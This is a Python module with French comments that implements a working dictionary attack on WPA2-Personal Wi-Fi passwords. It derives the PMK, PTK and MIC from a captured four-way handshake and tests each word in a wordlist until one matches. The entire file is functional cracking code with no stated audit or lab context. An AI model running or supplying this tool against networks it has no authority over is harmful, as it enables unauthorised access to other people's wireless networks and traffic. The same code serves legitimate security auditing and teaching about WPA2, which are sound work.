"""
Craquage de mot de passe WPA2-Personal par attaque dictionnaire.
Algorithme : PBKDF2-HMAC-SHA1 (PMK) + PRF-512 (PTK) + HMAC-SHA1 (MIC).
100% Python standard, aucune dependance externe.
"""

import hashlib
import hmac
import time
from dataclasses import dataclass
from typing import Callable, Optional
from cap_parser import HandshakeData


@dataclass
class CrackResult:
    handshake: HandshakeData
    found: bool
    password: str = ""
    attempts: int = 0
    duration: float = 0.0
    speed: float = 0.0  # mots/seconde


# ── Derivation cryptographique WPA2 ─────────────────────────────────────────

def _pmk(password: str, ssid: str) -> bytes:
    """PMK = PBKDF2(HMAC-SHA1, password, SSID, 4096 iterations, 32 bytes)."""
    return hashlib.pbkdf2_hmac(
        "sha1",
        password.encode("utf-8", errors="ignore"),
        ssid.encode("utf-8", errors="ignore"),
        4096,
        32,
    )


def _prf512(key: bytes, label: bytes, data: bytes) -> bytes:
    """
    WPA2 Pseudo-Random Function (PRF-512).
    Produit 64 bytes (512 bits) via iterations HMAC-SHA1.
    """
    result = b""
    for i in range(4):          # 4 x 20 bytes SHA1 = 80 bytes, on garde 64
        msg = label + b"\x00" + data + bytes([i])
        result += hmac.new(key, msg, hashlib.sha1).digest()
    return result[:64]


def _ptk(pmk: bytes, ap_mac: bytes, sta_mac: bytes,
         anonce: bytes, snonce: bytes) -> bytes:
    """
    PTK = PRF-512(PMK, label, min(AP,STA) || max(AP,STA) || min(N1,N2) || max(N1,N2))
    """
    mac_min   = min(ap_mac, sta_mac)
    mac_max   = max(ap_mac, sta_mac)
    nonce_min = min(anonce, snonce)
    nonce_max = max(anonce, snonce)
    data = mac_min + mac_max + nonce_min + nonce_max
    return _prf512(pmk, b"Pairwise key expansion", data)


def _verify(password: str, hs: HandshakeData) -> bool:
    """Retourne True si le mot de passe correspond au handshake capture."""
    try:
        ap_bytes  = bytes.fromhex(hs.ap_mac.replace(":", ""))
        sta_bytes = bytes.fromhex(hs.sta_mac.replace(":", ""))

        pmk = _pmk(password, hs.ssid)
        ptk = _ptk(pmk, ap_bytes, sta_bytes, hs.anonce, hs.snonce)

        kck = ptk[:16]          # Key Confirmation Key = premiers 16 bytes du PTK
        computed_mic = hmac.new(kck, hs.eapol_frame, hashlib.sha1).digest()[:16]

        return computed_mic == hs.mic
    except Exception:
        return False


# ── Chargement de la wordlist ────────────────────────────────────────────────

def load_wordlist(path: str) -> list[str]:
    words = []
    encodings = ["utf-8", "latin-1", "cp1252"]
    for enc in encodings:
        try:
            with open(path, "r", encoding=enc, errors="ignore") as f:
                for line in f:
                    word = line.rstrip("\n\r")
                    if 8 <= len(word) <= 63:   # WPA2 : 8-63 caracteres
                        words.append(word)
            return words
        except Exception:
            continue
    raise ValueError(f"Impossible de lire la wordlist : {path}")


# ── Fonction principale de craquage ─────────────────────────────────────────

def crack(
    handshake: HandshakeData,
    wordlist_path: str,
    progress_cb: Optional[Callable[[int, int, str], None]] = None,
) -> CrackResult:
    """
    Teste chaque mot de la wordlist contre le handshake WPA2.

    progress_cb(attempts, total, current_word) est appele toutes les 500 tentatives.
    """
    words = load_wordlist(wordlist_path)
    total = len(words)
    start = time.time()

    for i, word in enumerate(words, 1):
        if progress_cb and i % 500 == 0:
            progress_cb(i, total, word)

        if _verify(word, handshake):
            duration = time.time() - start
            return CrackResult(
                handshake=handshake,
                found=True,
                password=word,
                attempts=i,
                duration=duration,
                speed=i / duration if duration > 0 else 0,
            )

    duration = time.time() - start
    return CrackResult(
        handshake=handshake,
        found=False,
        attempts=total,
        duration=duration,
        speed=total / duration if duration > 0 else 0,
    )